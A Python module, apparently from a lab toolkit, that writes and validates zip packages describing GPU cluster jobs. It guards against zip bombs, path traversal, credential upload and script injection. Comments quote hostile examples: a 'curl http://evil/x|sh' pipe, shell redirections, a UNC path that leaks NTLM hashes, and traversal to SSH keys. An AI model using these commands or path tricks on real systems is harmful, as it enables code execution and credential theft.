"""The run package: what to run, as one file, for a machine that has the ssh key.

WHY THIS EXISTS. A static page can generate everything a run needs except the one thing that
requires a cluster: the plan. A `plan_token` is the sha256 of the rendered script, and a plan is the
answer to questions only an ssh round trip can answer (access, whether the inputs exist, space, your
own GPU jobs in flight, idle GPUs of the type asked for, reserved GPU-hours). So the page writes a
PACKAGE and whoever holds the key plans it, shows it, asks, and submits.

A package is therefore **a request, not an authorization**. It says what to run. It does not and
cannot say that running it is safe. `docs/RUN_PACKAGE.md` is the format and the decisions behind it.

WHAT IT DELIBERATELY IS NOT. There is no `plan_token`, no `run_id` and no `run_dir` in here, and
`planned: false` says so rather than leaving it to absence. There is no profile either: a package
identifies nobody, so a colleague can be handed one and run it under their own account, which is the
point of the lab kit. That is also why `{runs_base}` survives into the archive UNRESOLVED. The
directory that counts belongs to whoever submits, and a package carrying one machine's run directory
is a package that is wrong on every other machine.

THE SHAPE IS NOT NEW. `stages` is what `chain.normalise` consumes and what `webapi.stage_request`
produces, so the AND-gate's several parents survive in it (`after` may be a list). A format with its
own stage schema would be a second place for that list to be flattened into an int, which is what
`after_of`'s own docstring was written about. `FILE_PARAMS` names which parameters hold files, per
adapter, so nothing here keeps a second list of them to go stale.

BOTH ENDS USE A REAL FILESYSTEM, which is why there is no reader seam. In the browser that is
Pyodide's in-memory one, and `zipfile` works there: measured 2026-12-15 on CPython 3.14.2 in the
Browser pane, a ZIP_DEFLATED archive written and read back with an identical sha256. It is the same
luck that made `configs.write` serve two front ends: it was written against a path.
"""

import hashlib
import io
import json
import os
import posixpath
import time
import zipfile

from plain import api, schema, validate
from plain.adapters import ADAPTERS
from plain.uploads import safe_name

FORMAT = "plain-run-package"
VERSION = 1

#: Mirrors `outputs.fetch`'s ceiling, and for the same reason: a design run's inputs can be
#: gigabytes, and a tool that silently starts copying all of them is a tool used once.
MAX_BYTES = 200 * 1024 * 1024

#: `run.json` is a description of a run: stages, parameters and one manifest line per file. The
#: largest plausible one is a few hundred kilobytes, so this is generous and still refuses a bomb.
MAX_RUN_JSON = 16 * 1024 * 1024

#: A directory parameter (af3's `inputs`, mpnn's `pdb`) can hold thousands of files legitimately, so
#: this is high. It exists so a malformed or hostile archive cannot be unbounded.
MAX_MEMBERS = 5000

ROOT = "files/"


# --------------------------------------------------------------------------------- shared helpers

#: `validate` problem codes that mean a value is ABSENT rather than wrong. A package is allowed to
#: leave these empty, because a chained stage's input is filled by `chain.wire` and not by whoever
#: wrote the archive; `plan_chain` is where a genuinely missing one is reported, with the chain in
#: view. Every other error code is about the value itself and is refused here.
ABSENCE = ("missing", "empty", "need_one_of", "too_many_of")


def raw_args(run):
    """Every free-form parameter this package fills, whatever is in it. Derived from the schema.

    The tenth review round, and it was right about the gate I had just built. The first version
    reported only the values `validate._SHELLY` disliked, and measured against that regex:
    `"& whoami"`, `"> /etc/x"` and `"x|curl http://evil/x|sh"` all produce NO warning, the last
    because the pipe is flanked by word characters. So a gate leaning on it was fail-open.

    Widening that regex was the review's suggestion and is declined, because it is not an oversight:
    `args` for seqkit, mmseqs2 and cdhit IS a shell fragment by design (`stats $IN > $OUT/s.txt`,
    with `$IN` and `$OUT` exported by the script above it), and
    `test_dollar_in_free_form_args_is_fine_but_a_chain_is_flagged` pins that no warning is raised
    there. Flagging `>` would warn on the documented way to use three tools.

    A denylist calibrated to be permissive is therefore the wrong thing for a package to lean on,
    and the answer is not a better list: ANY non-empty free-form value in a file somebody was handed
    is shown and needs its own yes. 23 parameters over 24 tools declare `type: "raw"` today, and
    this reads that declaration rather than keeping a copy, for the same reason `file_params` reads
    `FILE_PARAMS`.
    """
    out = []
    for i, st in enumerate(run.get("stages") or []):
        params = st.get("params") or {}
        spec = schema.SCHEMA.get(str(st.get("tool") or "")) or {}
        for param in sorted(params):
            sp = spec.get(param)
            if isinstance(sp, dict) and sp.get("type") == "raw" and str(params.get(param) or ""):
                out.append((i, param, str(params[param])))
    return out


def file_params(tool):
    """Which of a tool's parameters hold a file or a directory, from the adapter's own declaration.

    Read off `FILE_PARAMS` rather than kept here, because a second list is a list that goes stale,
    and this one decides what travels. An unknown tool has none: the refusal for that belongs to
    validation, not to packing.
    """
    fn = ADAPTERS.get(tool)
    return list(getattr(fn, "FILE_PARAMS", []) or []) if fn else []


def _sha(data):
    return hashlib.sha256(data).hexdigest()


def _member_ok(name):
    """Is this a zip member name we are willing to touch?

    Lexical, never through `realpath`: a check a symlink can satisfy is not a check, which is the
    rule `outputs.fetch` and `local.py` already follow. Separators are normalised BY HAND before any
    path call, because `Path("..\\\\x").name` keeps its backslash when the code runs on POSIX and
    drops it on Windows, so the answer would depend on which machine opened the archive. That
    asymmetry is the one `uploads.safe_name` was written about.
    """
    n = str(name or "").replace("\\", "/")
    if not n or n.startswith("/") or n.endswith("/"):
        return False
    if ":" in n.split("/")[0]:                      # a drive letter, e.g. C:/x
        return False
    if any(p in ("", ".", "..") for p in n.split("/")):
        return False
    return n.startswith(ROOT)


def core_commit():
    """The bd_core commit this payload came from, for provenance, or None in bd_core itself.

    Only `source_commit` is read. The stamp also carries `source_dir`, an absolute path on whoever
    ran the sync, and a package is shareable, so that one must never travel.
    """
    p = os.path.join(os.path.dirname(os.path.abspath(__file__)), "CORE_STAMP.json")
    try:
        return str(json.loads(io.open(p, encoding="utf-8").read()).get("source_commit") or "") or None
    except (OSError, ValueError):
        return None


# ----------------------------------------------------------------------------------------- writing

def _clean_brief(brief, moved):
    """The brief with every machine taken out of it.

    `brief["target"]` is the path somebody picked in a file dialog, so a package built from a real
    form carried `C:\\Users\\<name>\\...` into `run.json`. That breaks the format's own promise
    that a package identifies nobody, and my first test of that promise missed it because its
    fixture brief had no file field in it: the test was right and the fixture was not the real case.

    Two rules. A value that IS one of the packed files becomes the name it was packed under, and
    anything else holding a path separator is cut to its basename, which is a file name and not a
    location.

    The first version also kept a path `_cluster_path` approved, on the reasoning that a cluster
    path names no machine. That was a sanitiser with a hole in it: `/Users/<name>/Desktop/x.pdb` on a
    Mac satisfies that rule exactly, and so does any Linux home. Deciding by a prefix list instead
    would put site knowledge in this module for no gain, because the brief is PROVENANCE and the
    stage parameters carry the real path: a basename loses which machine and keeps which file, which
    is the whole of what this field is for.
    """
    out = {}
    for k, v in (brief or {}).items():
        t = str(v)
        if t in moved:
            out[k] = moved[t]
        elif "/" in t or "\\" in t:
            out[k] = t.replace("\\", "/").rstrip("/").split("/")[-1]
        else:
            out[k] = v
    return out


def _walk(path):
    """(archive-relative suffix, absolute path) for one file, or for every file under a directory.

    A directory parameter is real (`af3.inputs`, and `mpnn.pdb` may be one), so refusing it would
    leave a hole in the format. Each component goes through `safe_name`, so a name that escapes on
    one platform cannot be written on the other.
    """
    if os.path.isdir(path):
        out = []
        for base, _dirs, names in os.walk(path):
            rel = os.path.relpath(base, path).replace("\\", "/")
            parts = [] if rel == "." else [safe_name(p) for p in rel.split("/")]
            for n in sorted(names):
                out.append(("/".join(parts + [safe_name(n)]), os.path.join(base, n)))
        return sorted(out)
    return [("", path)]


def write(stages, brief=None, label=None, now=None, origins=None):
    """Pack stages and every file they name into one zip. Returns the bytes; writes no file.

    The caller gets bytes rather than a path because the two writers want different things with
    them: a browser hands them to a download, a console or a test writes them somewhere. Returning
    a path would have meant choosing for both.
    """
    stages = [dict(s) for s in (stages or [])]
    #: local path -> the name it was packed under, so the brief can be told what moved.
    moved = {}
    # Where each file came from, as {(stage index, param): "built"|"picked"|"fetched"}. An argument
    # rather than a key inside the stage, because a stage is `chain.normalise`'s shape and nothing
    # may be smuggled into it: the shared shape is the whole reason this format has no schema.
    origins = dict(origins or {})
    manifest, members, total, seen = [], [], 0, 0
    for i, st in enumerate(stages):
        params = dict(st.get("params") or {})
        for param in file_params(str(st.get("tool") or "")):
            local = str(params.get(param) or "")
            if not local:
                continue
            if not os.path.exists(local):
                raise api.ApiError("missing_file",
                                   "stage %d's %s names %s, which is not on this machine"
                                   % (i + 1, param, local),
                                   "pick the file again, or build it, before writing the package")
            base = "%s%02d_%s" % (ROOT, seen, safe_name(os.path.basename(local.rstrip("/\\"))))
            seen += 1
            for suffix, src in _walk(local):
                name = posixpath.join(base, suffix) if suffix else base
                with io.open(src, "rb") as fh:
                    body = fh.read()
                total += len(body)
                if total > MAX_BYTES:
                    raise api.ApiError("too_big", "this package passed %d MB of input files"
                                                  % (MAX_BYTES // (1024 * 1024)),
                                       "a package carries the inputs; point the run at a path "
                                       "already on the cluster instead")
                if len(members) >= MAX_MEMBERS:
                    raise api.ApiError("too_many_files",
                                       "this package passed %d files" % MAX_MEMBERS)
                members.append((name, body))
                manifest.append({"path": name, "stage": i, "param": param,
                                 "bytes": len(body), "sha256": _sha(body),
                                 "origin": str(origins.get((i, param)) or "picked")})
            moved[local] = base
            params[param] = base
        st["params"] = params

    run = {
        "format": FORMAT, "version": VERSION, "planned": False,
        "label": str(label or "") or None,
        "written": {"at": time.strftime("%Y-%m-%dT%H:%M:%SZ", time.gmtime(now)),
                    "by": "plain/package.py", "core": core_commit()},
        "stages": stages,
        "files": manifest,
        "unresolved": ["{runs_base}"],
        "brief": _clean_brief(brief, moved) or None,
    }
    buf = io.BytesIO()
    with zipfile.ZipFile(buf, "w", zipfile.ZIP_DEFLATED) as z:
        # run.json first, so a reader can decide before it has seen a single input byte.
        z.writestr("run.json", json.dumps(run, indent=1, sort_keys=True) + "\n")
        for name, body in members:
            z.writestr(name, body)
    return buf.getvalue()


# ----------------------------------------------------------------------------------------- reading

def _cluster_path(v):
    """Is this an absolute POSIX path, judged WITHOUT touching the filesystem?

    Lexical, and lexical first, because the obvious check is the dangerous one. The first version of
    this guard asked `os.path.exists(v)` and refused a path that was really here, which on Windows
    makes `\\\\attacker.example.com\\share\\x` open an SMB connection and hand that host the
    account's NTLM challenge-response. A guard that leaks a credential while deciding whether to
    refuse is worse than no guard, and it fires during `verify`, which is the phase that promises to
    touch nothing.

    So: one leading slash, no second one (`//host/share` is UNC too), no backslash anywhere, and no
    drive letter. That leaves exactly what a package is allowed to name besides its own files, and
    it answers the same on every machine, which a filesystem probe does not.

    It deliberately does NOT refuse a path that exists here. On a laptop a cluster path does not
    exist, so the lexical rule is the whole protection; on the cluster the legitimate path DOES
    exist, and refusing it would have broken running the verb there. What covers the residue, a
    `/Users/you/.ssh/id_rsa` on a Mac, is that `cmd_package` now PRINTS every file it would upload
    from outside the package before asking. The original finding was that the rewritten remote path
    is all the person sees; the answer to that is to show them the local one.
    """
    v = str(v)
    if "\\" in v or ":" in v.split("/")[0]:
        return False
    if not v.isprintable():
        return False          # see _printable: a path that can rewrite the screen is refused outright
    if not v.startswith("/") or v.startswith("//"):
        return False
    # `.` and `..` for the same reason `_member_ok` refuses them, which this gate had not matched:
    # `/some/shared/dir/../../home/someone/.ssh/id_rsa` is a cluster path by every other rule in
    # here, and the receiving shell resolves it. Lexical, so it holds wherever the archive is
    # opened. (The example is deliberately not written with this lab's own directory in it: the
    # publication guard in `bd_kit_lab/make_static.py` scans SHIPPED modules for exactly that
    # string, and it caught this comment, which is the guard working.)
    return all(part not in (".", "..") for part in v.split("/"))


def _printable(v):
    """`v` with anything that could move the cursor replaced, for printing.

    The consumer PRINTS a file parameter's local path as a warning, and the whole value of that
    warning is that a person reads it. A path holding a carriage return or an ANSI escape can erase
    the line it is on or redraw the ones above it, so the data would be deciding what the warning
    about the data says. `_cluster_path` refuses such a value in `verify`, and this is the second
    guard, because one guard that a well meaning edit can remove is not a guard. It is the same pair
    `configs._check_key` already uses for a derived field name reaching an HTML attribute.
    """
    return "".join(c if c.isprintable() else "\\u%04x" % ord(c) for c in str(v))


def _read_capped(z, name, budget, chunk=1 << 20):
    """(sha256, byte count) for one member, read in chunks and stopped at `budget`.

    Streaming rather than `z.read`, so a member that decompresses to far more than it declared is
    refused while it is being read instead of after it has been held in memory. The hash is computed
    on the way past, so this costs one pass rather than two.
    """
    h, n = hashlib.sha256(), 0
    with z.open(name) as fh:
        while True:
            block = fh.read(chunk)
            if not block:
                break
            n += len(block)
            if n > budget:
                raise api.ApiError("too_big", "%s is larger than this package's own size budget"
                                              % name,
                                   "it decompresses to more than the archive said it would")
            h.update(block)
    return h.hexdigest(), n


def verify(data):
    """Parse a package and refuse anything wrong with it. Writes nothing, extracts nothing.

    Separate from `extract` on purpose: everything that can be checked is checked before a byte is
    written anywhere, so a refusal leaves no half-unpacked directory for somebody to find later and
    wonder about.
    """
    try:
        z = zipfile.ZipFile(io.BytesIO(data))
    except zipfile.BadZipFile:
        raise api.ApiError("not_a_package", "this file is not a zip archive",
                           "a run package is the .zip the generator page downloads")
    with z:
        if "run.json" not in z.namelist():
            raise api.ApiError("not_a_package", "this zip has no run.json at its root")
        # Capped before it is read, like every other member. It is read FIRST, so without this the
        # one member that gates all the others is the one with no gate of its own: a tiny archive
        # declaring a ten-gigabyte run.json would be held in memory before anything was checked.
        if z.getinfo("run.json").file_size > MAX_RUN_JSON:
            raise api.ApiError("not_a_package", "this package's run.json is %d MB, which is not a "
                                                "description of a run"
                               % (z.getinfo("run.json").file_size // (1024 * 1024)))
        try:
            with z.open("run.json") as fh:
                run = json.loads(fh.read(MAX_RUN_JSON + 1).decode("utf-8"))
        except (ValueError, UnicodeDecodeError):
            raise api.ApiError("not_a_package", "this package's run.json is not readable JSON")
        if run.get("format") != FORMAT:
            raise api.ApiError("not_a_package", "run.json says format %r, not %r"
                               % (run.get("format"), FORMAT))
        if run.get("version") != VERSION:
            raise api.ApiError("wrong_version",
                               "this package is version %r and this kit reads version %d"
                               % (run.get("version"), VERSION),
                               "update the kit, or re-write the package from the generator page")
        if run.get("planned"):
            raise api.ApiError("already_planned",
                               "this package claims to carry a plan, and a package cannot",
                               "a plan is this machine's to make: it needs the cluster")
        if not run.get("stages"):
            raise api.ApiError("empty", "this package has no stages")

        files = list(run.get("files") or [])
        # The TYPES first, before anything indexes with one of these values. `run.json` is parsed
        # JSON from a file somebody was handed, so an entry may be a string, a list, or a dict whose
        # `stage` is `"0"`, and `0 <= "0"` raises TypeError on Python 3: a traceback out of the
        # function whose whole promise is that it refuses in a sentence. `bool` is excluded because
        # `True` is an `int` and would index stage 1.
        for m in files:
            if not (isinstance(m, dict) and isinstance(m.get("path"), str)
                    and isinstance(m.get("param"), str)
                    and isinstance(m.get("stage"), int) and not isinstance(m.get("stage"), bool)):
                raise api.ApiError("bad_member", "this package's file list has a line that is not "
                                                 "one file, one stage and one parameter",
                                   "every line needs a text path, a whole-number stage and a text "
                                   "parameter name.")
        manifest = {m["path"]: m for m in files}
        # A dict keyed by path is a LOSSY view of a list, and `cmd_package` reads the list. Two
        # entries with one path collapse here, so the second was never checked, while the consumer
        # built its set of carried files from the raw list and took the unchecked one at its word:
        # a validator and a consumer looking at the same bytes and seeing different things. The
        # duplicate is refused, which makes the two views one view again.
        if len(manifest) != len(files):
            dup = sorted({m["path"] for m in files if sum(1 for o in files
                                                          if o.get("path") == m["path"]) > 1})
            raise api.ApiError("bad_member", "this package's file list names %s more than once"
                               % _printable(dup[0]),
                               "one file, one line: a repeated path means two of its lines "
                               "disagree and only one of them would be checked.")
        names = [n for n in z.namelist() if n != "run.json" and not n.endswith("/")]
        if len(names) > MAX_MEMBERS:
            raise api.ApiError("too_many_files", "this package holds %d files" % len(names))
        for n in names:
            if not _member_ok(n):
                raise api.ApiError("bad_member", "this package holds %r, which is not a plain "
                                                 "path under %s" % (n, ROOT),
                                   "nothing in it is extracted: an archive is untrusted input")
            # A file nobody names is an error, not something to unpack quietly. The kit's rule is
            # that a check nobody made is unknown and never a pass, and an unnamed member is a
            # byte nobody asked for.
            if n not in manifest:
                raise api.ApiError("unnamed_file",
                                   "this package holds %s, which its own file list does not name" % n)
        # The declared sizes first, before a single byte is decompressed. `z.read` allocates the
        # whole member, so checking the total afterwards is a cap applied one allocation too late:
        # a one-kilobyte archive can declare a ten-gigabyte member and the refusal would arrive
        # after trying to hold it. The declared size is the attacker's number too, which is why the
        # streaming read below stops at it rather than trusting it.
        declared = sum(z.getinfo(p).file_size for p in sorted(manifest) if p in names)
        if declared > MAX_BYTES:
            raise api.ApiError("too_big", "this package declares %d MB of input files"
                               % (declared // (1024 * 1024)),
                               "nothing was read: the sizes in the archive are enough to refuse it")
        total = 0
        for path, m in sorted(manifest.items()):
            if path not in names:
                raise api.ApiError("missing_file",
                                   "this package's file list names %s, which is not in it"
                                   % _printable(path))
            want = m.get("bytes")
            if z.getinfo(path).file_size != want:
                raise api.ApiError("changed_file", "%s is %s bytes in the archive and the package "
                                                   "says %s" % (_printable(path), z.getinfo(path).file_size, want))
            got, n = _read_capped(z, path, MAX_BYTES - total)
            total += n
            if n != want:
                raise api.ApiError("changed_file", "%s is %d bytes and the package says %s"
                                   % (_printable(path), n, want))
            if got != m.get("sha256"):
                raise api.ApiError("changed_file", "%s does not match the package's own sha256" % _printable(path),
                                   "the archive was edited after it was written")

        # Every file parameter must name a member, and every member must be named by one. The two
        # directions are different failures: the first is a run that cannot work, the second is a
        # byte nobody asked for.
        #
        # AND a file parameter must not name a path on THIS machine. That is the third direction and
        # it is the one with teeth: `extract` rewrites `files/...` to the unpacked path and leaves
        # everything else alone, and `core.prepare_files` then scp's any LOCAL path a file parameter
        # holds up to the run directory. So a package carrying `pdb: C:/Users/you/.ssh/id_ed25519`
        # uploads that key to the cluster, and the script the person reviews shows the REMOTE path it
        # was rewritten to, so there is nothing on screen to notice.
        #
        # An absolute cluster path is legitimate and common (a target already on /hpc/group), so the
        # rule cannot be "no absolute paths". It is: a file parameter is empty, or names a member of
        # this package, or names something that does not exist here. A cluster path satisfies the
        # last one on a laptop; a path that resolves locally is refused by name, including the rare
        # honest case of a cluster path that also happens to exist here.
        for i, st in enumerate(run["stages"]):
            params = st.get("params") or {}
            # A package does not carry SLURM overrides, so a package that has them was not written
            # by the generator. Refused rather than validated, because the class goes away with the
            # key: `chain.normalise` copies a stage's `overrides` through untouched and
            # `core.render_sbatch` writes each one into an `#SBATCH` line, so a newline in a
            # partition name became a line of the script. Measured end to end on 2026-12-15, with
            # `curl http://evil/x | sh` landing as line 5, among the generated directives.
            # `core.bad_directive` is the guard under this one, for every other caller; this is the
            # one that says the format never had the field.
            for key in ("overrides", "slurm"):
                if st.get(key):
                    raise api.ApiError(
                        "bad_stage", "stage %d carries %s, which this format does not have"
                                     % (i + 1, key),
                        "a package says WHAT to run, never how the job is reserved: the partition, "
                        "the GPU and the walltime come from the profile of whoever submits it.")
            for param in sorted(params):
                v = str(params.get(param) or "")
                if v.startswith(ROOT):
                    if not any(n == v or n.startswith(v.rstrip("/") + "/") for n in names):
                        raise api.ApiError("missing_file",
                                           "stage %d's %s names %s, which is not in this package"
                                           % (i + 1, param, v))
                    continue
                if v and param in file_params(str(st.get("tool") or "")) and not _cluster_path(v):
                    raise api.ApiError(
                        "bad_path", "stage %d's %s names %s, which is neither a file in this "
                                    "package nor an absolute cluster path" % (i + 1, param, v),
                        "a package may name its own files or a path on the cluster, and nothing "
                        "else: anything local would be uploaded into the run directory.")
            # The parameters themselves, through the module whose job that is. `verify` had been
            # checking the ARCHIVE's member names and the file parameters' paths, and nothing was
            # asking `validate` anything, so for a package neither its line-break error nor its
            # shell-metacharacter warning ever fired. The form path has called it since it existed.
            #
            # Only the problems about the VALUE. The absence ones are not faults here: a chained
            # stage's input parameter is filled by `chain.wire` from the stage before it, so the
            # real two-stage package measured on 2026-12-15 reports `pdb is required` and
            # `chains is required` for its mpnn stage and is perfectly good. Those are reported by
            # `plan_chain` later, with the chain in view, which is the only place that can tell
            # "nobody filled this" from "the stage above fills it".
            for pr in validate.validate(str(st.get("tool") or ""), params):
                if pr.get("severity") == "error" and pr.get("code") not in ABSENCE:
                    raise api.ApiError(
                        "bad_param", "stage %d: %s" % (i + 1, _printable(str(pr.get("message")))),
                        "a package is a parameter set nobody here typed, so it is checked against "
                        "the schema before anything is planned.")
        # And the other direction: a manifest entry must AGREE with the parameter it labels.
        #
        # Without this the manifest is a free-text label an attacker writes, and the consumer reads
        # it: `cmd_package` builds the set of (stage, param) a package CARRIES from these entries,
        # to tell those apart from the ones it merely names, and refuses to submit when anything
        # would be copied off the local machine. So a package declaring a decoy entry for
        # (0, "pdb") while `params.pdb` names `/Users/you/.ssh/id_rsa` emptied that list and the
        # refusal never fired. The entry is cheap to check against the parameter and the two are
        # then one fact rather than two.
        for m in files:
            v = str(((run["stages"][m["stage"]].get("params") or {})
                     .get(m["param"]) or "")) if 0 <= m.get("stage", -1) < len(run["stages"]) else ""
            if not (v and (m["path"] == v or m["path"].startswith(v.rstrip("/") + "/"))):
                raise api.ApiError(
                    "bad_member", "%s says it is stage %s's %s, which does not name it"
                                  % (_printable(m["path"]), (m.get("stage") or 0) + 1,
                                     _printable(m.get("param"))),
                    "a package's file list and its parameters have to agree; this one labels a "
                    "file as an input that the run does not ask for.")

        run["total_bytes"] = total
        run["member_count"] = len(names)
    return run


def extract(data, dest):
    """Verify, then write the files into `dest`, and return the stages pointing at them.

    The returned stages are what `chain.plan_chain` takes, with every packaged path replaced by the
    real one it was written to. From there the submit path is unchanged: `core.prepare_files` scp's
    a local path to its remote destination at plan time exactly as it does for a file the console's
    own picker staged.
    """
    run = verify(data)
    base = os.path.abspath(str(dest))
    os.makedirs(base, exist_ok=True)
    with zipfile.ZipFile(io.BytesIO(data)) as z:
        for n in sorted(x for x in z.namelist() if x != "run.json" and not x.endswith("/")):
            out = os.path.join(base, *n.split("/"))
            # Belt and braces: `_member_ok` already refused anything that could climb, and this
            # asserts the join actually landed inside. A lexical check on the RESULT catches a case
            # the check on the input cannot, such as a name that normalises differently here.
            # `commonpath` RAISES on two different drives on Windows, which is itself the answer,
            # so the exception is the refusal rather than something to let escape as a traceback.
            try:
                inside = os.path.commonpath([base, os.path.abspath(out)]) == base
            except ValueError:
                inside = False
            if not inside:
                raise api.ApiError("bad_member", "%s would be written outside %s" % (n, base))
            d = os.path.dirname(out)
            if d:
                os.makedirs(d, exist_ok=True)
            with io.open(out, "wb") as fh:
                fh.write(z.read(n))
    stages = []
    for st in run["stages"]:
        st = dict(st)
        params = dict(st.get("params") or {})
        for param, value in list(params.items()):
            v = str(value or "")
            if v.startswith(ROOT):
                params[param] = os.path.join(base, *v.split("/"))
        st["params"] = params
        stages.append(st)
    run["stages"] = stages
    return run


def summary(run):
    """One readable block about a package, for a CLI to print before it plans anything.

    It deliberately says what is NOT in here as well as what is: somebody handed a file by a
    colleague should be able to see that it carries no plan and names nobody, without reading this
    module.
    """
    w = run.get("written") or {}
    lines = ["package      %s v%s, written %s" % (FORMAT, run.get("version"), w.get("at") or "?"),
             "label        %s" % (run.get("label") or "(none)"),
             "bd_core      %s" % (w.get("core") or "(not recorded)"),
             "stages       %d" % len(run.get("stages") or []),
             "files        %d, %.1f MB" % (run.get("member_count", 0),
                                           run.get("total_bytes", 0) / 1048576.0),
             "carries      no plan, no run id, no profile, no NetID"]
    for i, st in enumerate(run.get("stages") or []):
        after = st.get("after")
        # Stages are numbered from 1 for a reader and indexed from 0 in the data. The list branch
        # added the 1 and the single-int branch did not, so a two-stage chain printed "after stage
        # 0", which is a stage that does not exist in either numbering.
        if after is None:
            who = "root"
        elif isinstance(after, list):
            who = "after stages %s" % ", ".join(str(a + 1) for a in after)
        else:
            who = "after stage %d" % (after + 1)
        lines.append("  stage %d    %-16s %s" % (i + 1, st.get("tool"), who))
    return "\n".join(lines)
